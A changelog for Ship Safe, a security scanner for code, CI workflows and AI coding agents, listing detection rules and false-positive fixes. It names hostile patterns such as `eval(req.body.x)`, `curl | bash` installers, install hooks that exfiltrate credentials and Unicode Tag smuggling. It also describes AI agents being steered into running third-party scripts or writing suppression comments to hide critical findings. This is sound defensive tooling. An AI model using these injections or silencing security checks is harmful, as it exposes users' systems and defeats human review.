- Ignore code-looking examples inside multiline comments for code-only rules,
  including placeholder URLs, insecure-cookie examples, missing exception
  handlers, and Express security-header checks. Regression tests preserve the
  same detections in executable code; the pinned benchmark's raw Express
  findings fall from 18 to 10 while vulnerable-corpus detection floors remain.

## [10.1.0] - 2026-09-14

### Fixed
- **Advisory citations are not agent payloads.** The pinned
  `cli/data/agent-advisories.json` table records disclosure URLs as evidence;
  the attestation agent no longer reports those URLs as unsigned executable
  resources. The exemption is scoped to Ship Safe's package-owned table, so a
  project file with the same name is still scanned.
- Added regression coverage for both the package table and a project file that
  reuses its filename.

---

## [10.0.0] - 2026-09-05

### Added
- **Hermes Agent 10.0 investigation coverage.** Ship Safe now records a pinned
  Hermes v0.21.0 baseline and traces security-relevant reachability across
  plugin manifests, network adapters, terminal backends, ACP, TUI, cron jobs,
  and credential-scoping paths. The coverage matrix documents what is checked
  and where external or custom schedulers remain outside the model.
- **Cron lifecycle evidence.** The scanner checks schedule definition,
  persistence, execution identity, cancellation, cleanup, and symmetry between
  guarded creation and later updates. It also checks that run-scoped authority
  is cleaned up on exception and retry paths.
- **MCP protocol compatibility.** The MCP server negotiates legacy initialize
  versions, supports the modern discovery request, and preserves result
  envelopes and server metadata for modern clients without changing legacy
  responses.

### Changed
- **Evidence-first release gates.** Hermes release evidence now exercises JSON,
  SARIF, and verdict-gate output and validates every cited location. Findings
  remain deterministic; advisory analysis does not suppress them.
- **Stable machine-readable evidence.** Audit and CI output carries Hermes
  lifecycle and credential-flow evidence, including the reachability basis and
  citations used to derive a verdict.

### Fixed
- **Named plugin scaffolding.** `ship-safe plugins new <name>` now creates the
  requested plugin instead of silently falling back to `my-rule.js`.
- **Shell-free doctor checks.** Fixed package-manager and registry commands are
  executed directly, avoiding Node's shell-spawn security deprecation warning.
- **Parseable red-team output.** JSON and SARIF modes no longer mix banners,
  policy summaries, or trend text into standard output.
- **Parseable benchmark output.** JSON mode now keeps presentation headers out
  of standard output.
- **Parseable ABOM output.** `abom --json` now emits only CycloneDX JSON,
  matching the existing AIBOM machine-output contract.
- **Stable env-audit output.** JSON mode now returns a structured clean result
  when a project has no environment files.
- **Parseable vetting output.** Skill and MCP manifest JSON modes no longer
  prefix reports with interactive headers or target metadata.
- **Strict diff scope.** Diff scans now exclude project-wide findings whose
  evidence is outside the changed-file set, and JSON mode emits only JSON.

## [9.9.0] - 2026-09-01

### Added
- **`CICD_AI_ACTION_UNPINNED`** — flags an AI or agent action in a workflow that
  is not pinned to a full commit SHA. Severity rises to critical when the
  workflow also carries broad write permissions or runs on
  `pull_request_target`; permissions are read per job, so a write grant in one
  job does not implicate an action in another. Thanks to **@xianjianlf2**.
- **Three Hermes plugin manifest rules** — a plugin with no author or source, a
  `register()` that wires a hook the manifest does not declare, and a plugin
  that binds a network listener without saying so. A Hermes plugin loads with
  full agent privileges, and the boundary is an operator reading the manifest
  before install. Thanks to **@AlvaroBalbin**.
- **Application corpus** — three real applications pinned by commit: an Express
  API, an auth-heavy Express app, a FastAPI service. The false-positive corpus
  is five libraries and two teaching fixtures, and a library has no request
  handlers, so the investigation layer barely engages with it. This corpus has
  no gate: it prints confirmations with their citations for a person to read,
  because a confirmation can only be checked by reading the code it cites.
- **Documentation for custom agent plugins.** Thanks to **@AlvaroBalbin**.

### Fixed
- **A call's return value read as its tainted argument** — `const result = await
  getArticles(req.query, id)` was confirmed on the grounds that `result` came
  from the HTTP request. It came from the database; the request was an argument.
  Every `const x = await something(req...)` confirmed, which is one of the most
  common lines in any web application. Transforms that hand their argument back,
  such as `JSON.parse`, still trace; an unknown call is a barrier, and a barrier
  this pass cannot see through is not a path it may confirm.
- **A rule about configuration answered by the tracer** —
  `RAG_NO_RELEVANCE_THRESHOLD` was confirmed because the query came from the
  request. True, and unrelated: whether a minimum similarity score is set is not
  a property of where the query came from. The line is whether the absent
  control sits on the path the value takes.
- **Markdown examples scanned as deployed source** — documentation is both prose
  and a container for code examples, and treating every token in it as shipped
  code made ordinary security guidance look like a vulnerability. Fenced blocks
  are now recognised by the CommonMark rules rather than by looking for a bare
  fence substring.

Both confirmation defects were found by auditing what the tool said about real
applications, one at a time, by hand. Six runs of the existing corpora had not
surfaced either: they measure how much the tool says, not whether it is true.

## [9.8.0] - 2026-09-01

### Added
- **Absence rules can follow a call one hop** — `AGENT_NO_COST_LIMIT` and
  `AGENT_NO_AUDIT_LOG` are answerable again. Both say the file sets no ceiling or
  writes no log *anywhere in it*, which a project-wide search contradicts rather
  than tests: `max_tokens` is a per-call argument and does not propagate. But it
  is normally set once, in whatever wraps the provider client, and every call
  site inherits it by calling that. The search now covers the file and the
  bodies of the functions it calls, and stops there — a control two hops away
  costs an unresolved finding rather than a wrong one.
- **Evidence schema on every finding** — each investigation pass now records a
  claim (source, verdict, rationale, citations) instead of writing its own
  ad-hoc field, and the finding's verdict is derived from those claims by fixed
  precedence: `reproduction` > `dataflow`/`chain` > `analysis` >
  `heuristic`. A cheaper pass can no longer overturn a more expensive one, and
  a claim whose citations do not resolve against the filesystem is recorded but
  excluded from the verdict. `VerifierAgent` and `DeepAnalyzer` emit claims;
  `audit --json` serializes evidence for findings that were actually
  investigated.
- **`ship-safe capabilities [path]`** — maps what an AI coding agent working in
  a repository can reach (permission grants, MCP servers and their tools,
  credentials, and the instruction files and privileged workflow triggers it
  ingests), then reports the combinations that are dangerous together while
  unremarkable apart: repo-controlled instructions reaching an unattended write
  capability, a wildcard tool approval over a credentialed server, agent write
  access reaching workflow secrets, and credentials written literally into agent
  config. Every chain step cites the file and line it was observed at.
  `--json` for machine output, `--env` to include the operator's own MCP servers.
- **`ship-safe investigate [path]`** — the evidence-first counterpart to `audit`.
  Runs the same sensors, then reports by verdict rather than by score: confirmed,
  likely, unresolved, refuted — each with the pass that decided it, the path the
  value or capability took, and the lines read to conclude it. Findings are
  grouped by location, so three rules firing on one `eval()` read as one thing
  to fix rather than three. Exits 1 on anything confirmed. `--all` details the
  unresolved and refuted buckets, `--deep` adds the LLM pass, `--json` emits the
  evidence.
- **Fixes are verified against the evidence, not the pattern** — `ship-safe
  agent` now judges a fix by whether the path closed. A finding whose detector
  stops firing is `resolved`; one that still matches but is now refuted is
  `neutralised`, which the old check reported as a failure even though it is
  usually the better fix; one where the evidence still stands is `unchanged`;
  and one that merely became uncertain is `weakened`, which is not proof of
  anything. Confirmed findings the edit introduced are reported separately,
  because a fix is an edit like any other.
- **Verdicts in SARIF** — findings carry their verdict and deciding pass into
  GitHub code scanning, where severity was otherwise the only thing separating a
  traced finding from an unexamined one.
- **Client-side taint sources and iterator call sites** — the tracer reaches DOM
  XSS. `location.hash`, `document.referrer`, `event.data` from postMessage and
  `window.name` are confirmed; an XHR or fetch response and browser storage stop
  at `likely`, because whether the value is attacker-shaped depends on what
  produced it. A function handed to `forEach`, `map`, or `filter` is now a call
  site whose argument is the receiver — `users.forEach(updateTable)` is how most
  real JavaScript passes data to a function, and a search for `updateTable(`
  never finds it.
- **`RedosReproducer`** — settles a backtracking finding by running it. The rule
  fires on the shape of a pattern; whether it actually backtracks depends on
  whether its parts are genuinely ambiguous, which a regex over a regex cannot
  see. The pattern is executed against generated input in a worker with a hard
  deadline: blowing the budget confirms the finding and records the input,
  finishing with linear growth refutes it. No network, no filesystem, no side
  effects. It declines patterns built at runtime, because guessing at one would
  run something the file does not contain.
- **Evidence-based CI gating** — `ci --fail-on-verdict confirmed|likely|none`
  blocks on what was established rather than on a severity label, and
  `--ignore-refuted` drops findings the investigation layer argued away. Both
  opt-in: refutation is a judgement, and a wrong one lets a real issue through
  silently. `ci --json` gains verdict counts.
- **Secret probing files evidence** — `SecretsVerifier` now records a claim at
  `reproduction` rank, the only pass that observes rather than reads. A key that
  authenticates against its provider is `confirmed`; one the provider rejects is
  `refuted`, with the rationale noting it is still committed. An indeterminate
  probe files nothing, since at that rank an empty claim would outrank every
  pass that did real work. Key material never reaches a claim, rationale, or
  citation. Available as `investigate --verify`; it never runs on its own,
  because probing discloses the key to a third party.
- **`AbsenceInvestigator`** — decides rules that assert a control is missing,
  which data-flow tracing cannot speak to at all: on OWASP NodeGoat every one of
  the 48 unresolved findings was of this kind and the tracer looked at none of
  them. These rules are scoped to a file while the claim they make is about an
  application, which is what makes them the noisiest category in the tool. The
  pass asks two questions of the whole project: is the precondition even met —
  is there an application here that could hold the control — and is the control
  applied anywhere. Either answer refutes and cites where; absent across the
  project raises the finding to 'likely' and no higher, since a rate limiter may
  live in a proxy or gateway this pass cannot see. Imports and commented-out
  code are never accepted as evidence a control is applied.
- **`DataflowInvestigator`** — a deterministic pass that traces a finding's value
  back to its origin instead of pattern-matching its neighbourhood: it walks
  assignments, destructurings, and coercions backwards from the sink and files a
  cited claim saying whether an untrusted source reaches it. Ranks above the LLM
  pass, so a traced path outranks a model's reading of the same file. JavaScript
  and TypeScript, within one file, taint-shaped rules only; it files nothing
  where it cannot see, and refutes only when *every* value reaching the sink is
  accounted for. Crosses one function boundary: when the value arrives as a
  parameter — the dominant shape in real handler code — it finds calls to the
  enclosing function and continues in the caller, including across files, with
  each hop citing the file it was read in.
- **Capability chains in `audit`** — the chains from `ship-safe capabilities`
  now run as part of a normal audit and are scored with everything else.
- **Verdict benchmark** — `npm run benchmark:verdicts` scores the investigation
  layer rather than detection: how many known-real findings it settles, how much
  labeled noise it refutes, and whether it ever refutes a true positive. False
  refutations and unlabeled safe-control findings are hard CI failures; the other
  two metrics are ratchets recorded in `benchmarks/verdicts.json`. Deterministic
  and gated in CI; `--llm` runs the model pass ungated.

### Fixed
- **Scans of a repository checked out under a directory named `test`,
  `fixtures`, `examples`, or `benchmarks`** — test and example exclusions
  matched the absolute path, so a project at `~/fixtures/my-api` had every file
  skipped. The same rule silenced the project's own false-positive harness: a
  pinned checkout of express reported 1 finding scanned in place and 20 scanned
  anywhere else. These patterns describe a file's role within a project and are
  now matched against the path relative to the scan root.
- **Scores that reported 100/100 while holding findings** — code scope was
  inferred from the absolute path too, so findings in such a repository were
  classified as test code and excluded from posture. A deliberately vulnerable
  application scanned in place reported "Findings: 0 | Observed: 73" and passed
  a gate. Scope is now resolved once, centrally, against the root being scanned.
- **`scan` reporting findings in comments** — the fast path does not run the
  investigation layer, so nothing downstream refutes a match on prose. A doc
  comment reading `eval(req.body.x)` as an example was reported as a
  high-severity code vulnerability. Rules about code that executes are now
  skipped on comment and docstring lines; secrets are exempt, because a key
  written in a comment has leaked exactly as thoroughly as one written in code,
  and documents are exempt, because an instruction in one is the finding.
- **Findings confirmed against comments** — the data-flow tracer traced prose. A
  doc comment containing an example produced three confirmed critical findings
  against this project's own repository. The tracer skips comments and
  docstrings, and rules about code that matched one are refuted outright.
- **Traces seeded from the name being assigned to** — seeding took identifiers
  from the whole line, including the assignment target. Two consequences, in
  opposite directions. An assignment sink such as `element.innerHTML = safe`
  could never be shown safe, because refutation requires every input to resolve
  and the target never does. And a variable reassigned later in a file was
  traced back to its own previous value: in hermes-agent, `signed_content = ...`
  at one line was confirmed on the strength of a different assignment to the
  same name seventy lines earlier, which that line overwrites. Seeds now come
  from the right of an assignment.
- **False refutation of live code after a commented-out fix** — the verifier's
  dead-code check read a `throw` inside a `/* */` block as real control flow and
  marked the live code below it unreachable, refuting a genuinely exploitable
  finding. Found against OWASP NodeGoat's `allocations-dao.js`, where a
  commented-out fix sits directly above the NoSQL injection it was meant to
  replace.
- **False refutation of a finding inside a multi-line statement** — a `return {`
  above a finding was counted as preceding dead code when it was in fact the
  opening of the statement the finding belongs to.

## [9.7.6] - 2026-08-28

### Fixed
- Reduced false positives in authentication rate-limit, file-upload type
  validation, document.write XSS, SSRF, and typosquat detection.
- Dependency findings now render a stable package name when the scanner
  receives a vulnerability record with `name` or only `id`.

## [9.7.5] - 2026-08-19

### Added
- **Unicode Tag smuggling detection** across agent instruction files, Hermes
  skills, and `scan-skill`, including decoded payload context and an explicit
  allowlist for legitimate UK subdivision flag sequences.
- **Hermes fail-open adapter allowlist detection** for configurations that can
  expose adapters without a bounded allowlist.
- **Nested MCP permission re-grant detection** for wildcard or broader nested
  permissions that undo a parent tool restriction.

### Fixed
- Large `ci --json` reports now flush reliably before the process exits, with
  bounded stdout handling and a timeout for stalled writes.
- PII storage encryption checks are scoped to relevant SQL, ORM, and object
  declarations so unrelated comments and descriptive strings do not suppress
  real findings.
- Agent-chain mitigation matching is scoped to the relevant declaration,
  reducing false suppressions from unrelated permission text.
- Supabase service-role JWT and Auth0 secret detection now validate the
  surrounding token context more precisely.

### Contributors
- [@Vermitrude](https://github.com/Vermitrude) — agent-chain mitigation
  hardening in [#152](https://github.com/asamassekou10/ship-safe/pull/152).
- [@AlvaroBalbin](https://github.com/AlvaroBalbin) — Supabase JWT validation in
  [#154](https://github.com/asamassekou10/ship-safe/pull/154).
- [@Dessalines39394](https://github.com/Dessalines39394) — Star History
  documentation fix in [#155](https://github.com/asamassekou10/ship-safe/pull/155).

## [9.7.4] - 2026-08-09

### Added
- **Inline GitHub PR findings** — `ship-safe ci --github-inline` can post
  critical and high findings directly on changed lines, with stable
  fingerprints that prevent duplicate comments on reruns.
- **Safer GitHub Action defaults** — the Action can opt into inline comments
  with `inline: true` and refuses fork `pull_request_target` scans that could
  execute untrusted checkout content with privileged context.

### Fixed
- GitHub Action CI output now uses the bundled Ship Safe version, preserves
  the configured severity gate, and produces SARIF from the primary scan.

## [9.7.3] - 2026-08-09

### Fixed
- **A repository with a critical finding could still grade A.** The asymptotic
  deduction curve added in 9.7.0 restored resolution at the high end and made
  the low end far too generous: a single command injection scored 91.4 and
  graded **"A — Ship it!"**, while `ci` on the same repository exited 1. Two
  parts of the tool were telling a user opposite things about the same code,
  and the friendlier one was wrong.

  The worst finding now caps the grade. Any critical caps at D regardless of
  score, which is the line SonarQube draws — its security rating is set by the
  most severe issue, not by how many there are. The score is unchanged and
  still answers the volume question.

  Deliberately narrow: highs and mediums do not cap. They are
  confidence-weighted and noisier, and capping on them would move most of the
  corpus for less reason.

  Corpus effect is one project. `requests` goes B to D on its single critical,
  which is the `GIT_HISTORY_SECRET` test-fixture key already documented as a
  known false positive. It should stop grading D once that is fixed, which is
  the right incentive.

- Duplicate and false-negative detections are covered by the detection floor
  and calibration regression tests.

### Added
- **`docs/design.md`** — what the tool is for, the four ideas that shape it,
  how we verify any of it, and what we deliberately do not do. Written during a
  coherence pass over 9.7.0, which is what surfaced the grading bug above.
- Language-scoped LLM security rules for JavaScript and Python, with regression
  coverage that keeps cross-language output handling detection intact.
- Release version consistency checks for package metadata and MCP server
  metadata.

---

## [9.7.2] — 2026-08-08 — Claude Code protection status

### Added
- Claude Code status line support showing `Protected by Ship Safe` only when the real-time hooks are installed and ready.
- MCP `ship_safe_status` tool for Codex and other MCP clients, with an explicit distinction between availability and automatic lifecycle protection.
- Claude Code and Codex integration documentation and regression coverage for status reporting.

### Fixed
- Claude hook installation now preserves an existing status line instead of overwriting another integration.
- Release metadata and package lock versions are aligned at `9.7.2`.

## [9.7.1] — 2026-08-07 — MCP and Codex integration

### Added
- Codex MCP integration guidance and a bounded `scan_repo` response for large repositories.
- Regression coverage for MCP scoring and asynchronous stdio responses.

### Fixed
- MCP scans now use the current scoring engine API instead of the removed `score()` method.
- MCP stdio waits for asynchronous scans to finish before closing the process.
- `suppress_finding` refuses paths outside the MCP workspace, including symlinks that resolve outside it.

## [9.7.0] — 2026-08-05 — Calibration

This release changes what existing scans report and how `ci` decides to fail.

It came out of pointing the scanner at a large, actively maintained AI agent
codebase and taking the result seriously. [hermes-agent](https://github.com/NousResearch/hermes-agent)
at `743dc94` produced **6,948 findings** on the first run and graded 13/F. It
now produces **785**, an 89% reduction, and every rule changed to get there is
listed below.

Detection did not move. NodeGoat holds at 74 findings / 9 critical / 18 high
across the entire release, and the clean corpus improves from 73 findings to 57.

Two things behind the noise turned out to be structural rather than a matter of
tuning, and both are fixed here: rules that assert an absence could not fail,
and the score saturated after three to five findings per category. The second
is why `ci` now gates on severity instead.

### Added
- **MCP allowlist bypass detection** in `MCPSecurityAgent`:
  - `MCP_ALLOWLIST_WILDCARD` flags wildcard tool allowlists (`["*"]`, `"all"`) in project-local MCP configs.
  - `MCP_TOOL_ALIAS_BYPASS` flags tool alias mappings that can route allowlisted names to different tools.
  - `MCP_NESTED_PERMISSION_OVERRIDE` flags nested permission blocks with wildcard expansion inside server entries.

### Added
- **Rules can declare a language.** A pattern may now carry `langs: ['js']`, and
  `scanFileWithPatterns` skips it on files of another language. Absent the
  field a rule runs everywhere, so this is additive and can be adopted agent by
  agent.

  This is the abstraction whose absence caused the 9.6.4 bug: an Express upload
  rule matched the substring `path.join(` inside Python's
  `os.path.join(self.root_path, filename)` and reported critical on Flask's own
  config loader. The regex was patched then; nothing let the rule say which
  language it described.

  Files with no language of their own — `.json`, `.yml`, `.md` — are never
  skipped, because dropping a JS-scoped rule on a JSON config would be a
  detection loss dressed up as precision.

  `SSRFProber` is the first agent converted: five rules scoped, four left alone
  because their syntax is genuinely mixed. On hermes-agent this removes 20
  false positives, all `memory_manager.fetch(query)` style local calls in
  Python matching a rule written for `fetch()` the browser API.

  It also removes five criticals from DVWA, which is worth stating plainly
  since a drop in the vulnerable corpus normally means lost detection. All five
  were `fetch(url, {...})` inside `<script>` blocks in PHP templates. That is
  browser JavaScript making a client-side request, and client-side fetch is not
  server-side request forgery. NodeGoat did not move.

### Fixed
- **Five rules recalibrated against a large Python agent codebase.** Scanning
  [hermes-agent](https://github.com/NousResearch/hermes-agent) (~8,400 files) at
  `743dc94` produced **6,948 findings**, and five rules accounted for 4,684 of
  them. Each turned out to be a defect rather than a threshold problem.

  - `PII_EMAIL_HARDCODED` (2,037 → 0 on that repo). Two bugs. The `noreply`
    exclusion was anchored to the first domain label, so GitHub's
    `<id>+<user>@users.noreply.github.com` privacy addresses — the ones GitHub
    issues *specifically* to keep a contributor's real address private — never
    matched it. And a contributor credit map was reported once per entry: 1,963
    findings from `scripts/release.py` alone, 28% of the entire report. Files
    holding more than 10 addresses now produce one `PII_EMAIL_DIRECTORY`
    finding describing the file, and `.mailmap` / `AUTHORS` / `CONTRIBUTORS`
    are skipped outright. A single stray address still reports as before.
  - `AGENT_NO_AUDIT_LOG` (1,904 → per-file). The rule asserted the *absence* of
    logging using a negative lookahead placed after `[\s\S]{0,300}`. A
    variable-length gap backtracks until the lookahead succeeds, so the
    assertion could never fail and every line mentioning `tool_call` fired. Now
    a structural check: at most one finding per file, and any logger in the
    file refutes it.
  - `AGENT_MEMORY_NO_EXPIRY` (234 → per-file). Same defect, same fix.
  - `AGENT_OUTPUT_TO_ACTION` (329 → 0 on that repo). Matched any `.run` within
    100 characters of a variable named `result`, which is `subprocess.run` in
    every Python CLI ever written. Now requires the action to be invoked on the
    model output itself.
  - `SSRF_INTERNAL_IP` (312 → 102). Fired on bare private-IP literals, so
    local-first software binding loopback on purpose was reported 312 times for
    following its own documentation. Now requires an outbound-request context.

  Total on hermes-agent: **6,948 → 2,264**, a 67% reduction, with triage of the
  remaining long tail still to come. Detection is unchanged: NodeGoat holds at
  74 findings / 9 critical / 18 high, and DVWA's criticals and highs are
  identical, its only two lost findings being `$_DVWA['db_server'] =
  '127.0.0.1'` in translated READMEs. The clean corpus improves from 73
  findings to 67.

  Continued through the long tail, another nine rules:

  - `AGENT_NO_COST_LIMIT`, `AGENT_NO_OUTPUT_SCHEMA`, `LLM_NO_COST_LIMIT` and
    `OAUTH_NO_STATE` carried the same never-failing absence assertion.
    `OAUTH_NO_STATE` was worse: its alternation put the lookahead on only the
    last branch, so the first two matched any mention of an authorize URL
    unconditionally. Spend control is now asked once per project, where a
    budget is actually configured.
  - `SQL_INJECTION_TEMPLATE_LITERAL` listed `CREATE` as a bare alternative, so
    ``showToast(`Create failed: ${e}`)`` was 24 criticals on a file browser.
    `PYTHON_SQL_FSTRING` flagged `f"Select a model ({n} available)"`. Both now
    require clause structure — SELECT with FROM, UPDATE with SET — instead of a
    keyword.
  - Patterns can now set `skipComments`. A comment explaining why code *avoids*
    the cloud metadata endpoint is not access to it, and that was every
    `SSRF_CLOUD_METADATA` hit. `SSRF_INTERNAL_IP` also stops flagging loopback
    OAuth redirect URIs, which RFC 8252 recommends for native apps.
  - `CODE_INJECTION_EVAL_GENERIC` counted any method named `eval` — `cdp.eval`,
    the Chrome DevTools Protocol helper, 126 times. `API_UPLOAD_NO_TYPE_CHECK`
    matched `filename)` in any language, the same mistake 9.6.4 fixed next door.
    `TIMING_ATTACK_COMPARISON` flagged two locally held values compared to each
    other. `AGENT_TOOL_SHELL_ACCESS` fired on any file containing the word
    "tools" and a subprocess call.
  - `SlopSquatAgent` resolved every import against the root `package.json`, so
    in a workspace every sub-package dependency looked hallucinated. It now
    walks up from the importing file the way Node does. 137 → 33.

  **hermes-agent: 6,948 → 818, an 88% reduction.** Clean corpus 73 → 57;
  express and flask reach C, requests B. NodeGoat did not move by a single
  finding. hermes-agent is now a pinned clean-corpus entry.

- **`MCPSecurityAgent` referenced `createFinding` without importing it.** The
  new per-file tool-validation check threw a `ReferenceError` that the
  orchestrator swallowed, taking the rest of that agent's output for MCP server
  files with it.

- **`COOKIE_NO_HTTPONLY` reported correctly configured cookies as insecure.**
  Its lookahead floated after whichever attribute matched rather than being
  pinned to the options object, so `{ httpOnly: true, secure: true, path: '/' }`
  matched on `path` and then asked whether `httpOnly` appeared *after* `path`.
  It does not, so the rule fired. Now anchored at the call opener.

  This was found by auditing the shape described below, and it was the only
  unambiguous false positive in the group.

### Changed

- **`ci` now gates on severity, not on the composite score.** The default is
  `--fail-on critical`; `--fail-on high|medium|none` adjusts it. `--threshold`
  still works and still wins when passed explicitly, so pipelines that pinned a
  score — including the GitHub Action, which always passes one — keep their
  existing behaviour.

  The old default was `score < 75`. A composite score is a poor gate, and no
  comparable tool uses one: Snyk gates on `--severity-threshold`, Trivy on
  `--severity`, and SonarQube's security rating is set by the worst finding
  rather than the volume of findings. Ours could not distinguish 30 findings
  from 7,000, so a pipeline gating on it was gating on noise.

- **Code-quality findings no longer affect the security score.** A new
  `quality` category is reported but never scored, and `RUST_UNWRAP_IN_PROD`
  plus the maintainability half of the `EXCEPTION_*` family now route to it.
  SonarQube draws the same line — code smells never touch its security rating.
  The security-relevant exception rules (`EXCEPTION_STACK_IN_RESPONSE`,
  `EXCEPTION_FULL_ERROR_RESPONSE`, and the unhandled-rejection rules) are
  unchanged, because the classification is per rule, not per agent.

- **`AGENT_REMOTE_EXEC_INSTRUCTION` distinguishes whose host is being piped
  into a shell.** A project documenting its own installer drops to `low`; a
  third-party host stays at `high`. The Friendly Fire threat is an agent being
  steered into running *someone else's* script, and an agent already working
  inside the repository gains nothing from the project's own install line.
  hermes-agent reported 32 of these, every one its own documented
  `curl | bash` repeated across translated READMEs.

### Known issues

- The score saturates after 3–5 medium findings per category, which is why
  hermes-agent reports the same 13/F at 799 findings as it did at 6,948.
  Tracked in #107.

- Roughly a dozen rules still write an absence check as a negative lookahead
  after a variable-length gap. An earlier draft of this entry called all of
  them broken; that was wrong, and the correction is worth recording. The
  defect only bites when the trigger token recurs after the mitigation, which
  is common for `tool_call` (hence `AGENT_NO_AUDIT_LOG`'s 1,904 findings) and
  rare for the rest. Probed individually with the mitigation present and a
  single trigger, only `COOKIE_NO_HTTPONLY` misfired. The remainder are
  fragile rather than broken, and `cli/__tests__/absence-rules.test.js` now
  guards the quiet direction for the ones that matter. Tracked in #106.

---

## [9.6.4] — 2026-08-03 — Upload Rule Scoping

### Fixed
- **`API_PATH_IN_FILENAME` no longer fires on Python or Ruby.** The rule targets
  Express file uploads, but `path.join` was unanchored, so it matched the
  substring inside Python's `os.path.join(self.root_path, filename)`. Combined
  with a bare `filename` alternative, it reported **critical** on Flask's own
  config loader (`src/flask/config.py:204,290`). The pattern now refuses a
  preceding identifier or dot, and requires a property access such as
  `file.originalname` or `req.body.name` rather than any variable named
  `filename`. All four Express attack shapes still match; verified against
  NodeGoat and DVWA, whose findings are unchanged.

  Our own [false-positive benchmark](benchmarks/false-positives/) surfaced this,
  which is what it is for. Clean-corpus criticals drop from 3 to 1, and flask
  from 30 findings / 2 critical to 28 / 0.

- **Dev dependency `brace-expansion` 5.0.8 → 5.0.9** ([GHSA-rgw5-rvv9-x895]
  (https://github.com/advisories/GHSA-rgw5-rvv9-x895)). Transitive under eslint,
  devDependencies only, so no published release was affected.

- **GPT-Red test no longer makes live API calls.** A test asserting offline
  behaviour did not pin itself offline, so any contributor with a provider key
  in their environment got a spurious failure and a real API charge from
  `npm test`.

---

## [9.6.3] — 2026-08-03 — False Positive Reduction

This release changes what existing scans report. It came out of measuring the
scanner against real projects rather than against fixtures we wrote ourselves.

Four mature, heavily reviewed codebases scored like this before:

| project  | findings | score |
|----------|----------|-------|
| express  | 811      | 31 / F |
| requests | 110      | 30 / F |
| flask    | 104      | 25 / F |
| chalk    | 6        | 83.6 / B |

Express, requests and flask are among the most audited code in open source.
Fourteen criticals in requests were not real. After this release:

| project  | findings | score |
|----------|----------|-------|
| express  | 28       | 59.5 / D |
| requests | 17       | 70.9 / C |
| flask    | 36       | 43.6 / D |
| chalk    | 6        | 83.6 / B |

Detection is unchanged. The regression corpus still reports 100% scenario
recall and 100% clean-control pass, and a comparison against NodeGoat and DVWA
confirmed no real detection was lost: every finding that disappeared was either
in a test directory or a false positive, including one that fired on English
prose in an HTML help page.

### Changed
- **`audit` and `ci` no longer scan test, fixture, and example paths by
  default.** `scan` has excluded them for a long time, documented as reducing
  false positives, but the other two commands did not, so the same repository
  could be clean under one command and fail under another. 89% of all findings
  across the four projects above came from these paths. Express alone produced
  601 `API_NO_SECURITY_HEADERS` findings, of which 528 were in `test/`, 71 in
  `examples/`, and 2 in `lib/`. Pass `--include-tests` to restore the previous
  behaviour.
- **`COOKIE_NO_HTTPONLY` now requires an actual cookie-set call.** It matched
  the word "cookie" within 100 characters of an option name, so it fired on any
  code that merely discusses cookie configuration. On Flask it flagged three
  keys of a config dict that sets `SESSION_COOKIE_HTTPONLY: True` two lines
  below, and a docstring describing the Domain parameter.
- **Findings about the machine running the scan are separated from findings
  about the repository.** `MCPSecurityAgent` reads globally configured agent
  servers from the home directory, which is useful to a developer and
  meaningless to a pipeline. Those findings previously moved the project's
  score and, more seriously, were written into `--sarif` output: uploading that
  to code scanning published the names of someone's personal agent servers into
  a repository's security tab. They are now excluded from the score and from
  every serialized format, and skipped entirely by `ci` unless
  `--check-global-agents` is passed. Interactive output still shows them.

### Added
- **Python install-hook detection** (`InstallGuardAgent`). Inspects `setup.py`
  and local PEP 517 build backends resolved from `pyproject.toml` for
  credential-store access, secret exfiltration, decoded or dynamic execution,
  and destructive operations against the home directory. Build hooks run during
  installation, so they are an auto-run entry point in the same class as npm
  lifecycle scripts. Thanks @happykawayigt.
- `--include-tests` on `audit` and `ci`.
- `--check-global-agents` on `ci`, for persistent self-hosted runners where a
  poisoned global agent config is a real concern.
- `scope` on findings, `'project'` by default. Environment-scoped findings
  inherit the handling above, so future environment checks do not have to
  reimplement it.

### Fixed
- `ci` ignored `.ship-safeignore`, so the command built for pipelines was the
  only one that did not honour the user's own suppression config.
- `--threshold 0` was falsy and silently became 75, making a report-only run
  impossible to request.
- `ci --json` emitted scores like `29.900000000000006`.

### Known limits
- Flask still scores D on 36 findings. The remainder is a mix rather than one
  systemic cause.
- PHP's positional `setcookie('id', $v, 3600, '/')` is matched by neither the
  old nor the new cookie rule, since no literal option keyword appears.
- The measurements above are findings on projects with no known active
  vulnerabilities. That is a proxy for a false-positive rate, not a verified
  one.

## [9.6.2] — 2026-08-02 — Privileged CI Handoff Detection

### Added
- Added structural CI/CD detection for privileged PR and artifact handoff
  chains in `CICDScanner`:
  - `CICD_PR_TARGET_UNSAFE_CHECKOUT` flags `pull_request_target` workflows
    that check out PR-controlled code inside a privileged job.
  - `CICD_PR_TARGET_EXECUTES_UNTRUSTED_CODE` flags privileged PR workflows
    that run build, test, package-manager, or shell commands after checking
    out PR-controlled code.
  - `CICD_WORKFLOW_RUN_UNVERIFIED_ARTIFACT_EXEC` flags `workflow_run` jobs
    that download and execute artifacts without a digest, signature, or
    attestation check.

### Tests
- Added regression coverage for unsafe `pull_request_target` checkout,
  privileged PR code execution, unverified `workflow_run` artifact execution,
  verified artifact false-positive handling, and metadata-only
  `pull_request_target` workflows.

---

## [9.6.1] — 2026-08-01 — MCP & Kimi K3 Coverage Notes

### Added
- Added release notes for `MCP_ENV_SECRET_PASSTHROUGH`, which flags repo-local
  MCP configs that pass secret-like environment variables such as
  `OPENAI_API_KEY` or `AWS_ACCESS_KEY_ID` directly to MCP server processes.
- Added release notes for Kimi K3 / OpenAI-compatible tool-call fixture
  coverage so users can see that tool-call security regressions are exercised
  against realistic payloads.

---

## [9.6.0] — 2026-07-26 — Suppression Floor & Pipeline Ingestion

Two changes here alter what existing scans report. Both are deliberate, and
both can move a score that previously looked clean.

### Changed
- **`ship-safe-ignore` no longer silences `critical` findings.** The comment
  was designed for a human deciding a finding is a false positive. That
  assumption no longer holds on its own: the code being scanned is
  increasingly written by an AI agent, and an agent that can emit a line of
  source can emit the suppression comment on the line that matters.

  A file containing a live AWS key and `eval(req.body.x)`, each with the
  comment appended, previously scored **96.4/A**. It now scores **66.4/C**.

  Everything below `critical` behaves exactly as before, so existing
  suppressions on medium and high findings keep working. **If you rely on
  `ship-safe-ignore` for a critical-severity false positive, that finding will
  come back and your score will drop.**
- Suppressions are now counted. Agents track how many findings a scan was
  asked not to report, and the scan result carries a `suppression` summary, so
  a run that silenced findings can no longer read like one that had none. An
  attempt to suppress a `critical` is counted separately, since that is a
  signal rather than a no-op.

### Added
- **Ungoverned continuous ingestion detection** (CICDScanner). A pipeline that
  resolves a mutable third-party reference, builds it, and deploys the result
